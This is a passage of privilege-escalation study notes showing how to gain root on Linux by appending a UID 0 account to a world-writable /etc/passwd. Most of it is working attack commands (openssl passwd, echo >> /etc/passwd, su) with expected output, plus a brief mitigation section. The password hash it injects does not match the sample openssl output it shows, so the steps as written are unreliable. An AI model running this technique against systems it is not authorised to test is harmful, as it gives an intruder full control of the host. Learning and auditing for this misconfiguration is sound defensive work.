## 🔐 18.3.2. Abusing Password Authentication

### 🎯 Objective
Leverage misconfigured file permissions on `/etc/passwd` to create a root-equivalent user and escalate privileges.

---

### 🧠 Background

- Normally, password hashes are stored in `/etc/shadow` (not readable by non-root).
- **Historically**, `/etc/passwd` stored both user info and password hashes.
- **If `/etc/passwd` is world-writable**, and a valid hash is injected:
  - It **overrides** the shadow entry.
  - Linux allows authentication using `/etc/passwd` directly.

---

### 🔍 Step-by-Step Exploitation

#### 🧾 1. Generate a password hash
```bash
openssl passwd w00t
```

📌 Example Output:
```
Fdzt.eqJQ4s0g
```

This is a crypt-style hash of `w00t`.

---

#### 🛠️ 2. Inject a fake root user into `/etc/passwd`

```bash
echo 'fire:$1$z6d06lvW$5KuG.zrS3so3w.msUl6sj0:0:0:root:/root:/bin/bash' >> /etc/passwd
```

🧠 Format:
```
username:password_hash:UID:GID:comment:home:shell
```

- `UID=0` and `GID=0` → Root privileges.

---

#### ✅ 3. Switch to new root account

```bash
su fire
Password: w00t
```

Then confirm:
```bash
id
```

📌 Expected:
```
uid=0(root) gid=0(root) groups=0(root)
```

---

### 🛡️ Mitigation

- `/etc/passwd` should always be:
  ```bash
  -rw-r--r-- 1 root root ...
  ```

- Never allow **write access** to regular users.
- Audit file permissions with tools like:
  ```bash
  find /etc -type f -perm -o+w 2>/dev/null
  ```

---

### 📍 Summary

| Target File       | `/etc/passwd`                |
|-------------------|------------------------------|
| Exploit Type      | File permission misconfig    |
| PrivEsc Method    | UID 0 user via password hash |
| Required Tools    | `openssl`, `echo`, `su`      |
| Root Access Gained? | ✅ Yes                      |

---

### 🚨 Note

This technique is **devastatingly effective** when misconfigurations exist. Always check:
- `ls -l /etc/passwd`
- `getfacl /etc/passwd`
- And try writing a test line to verify if writable.

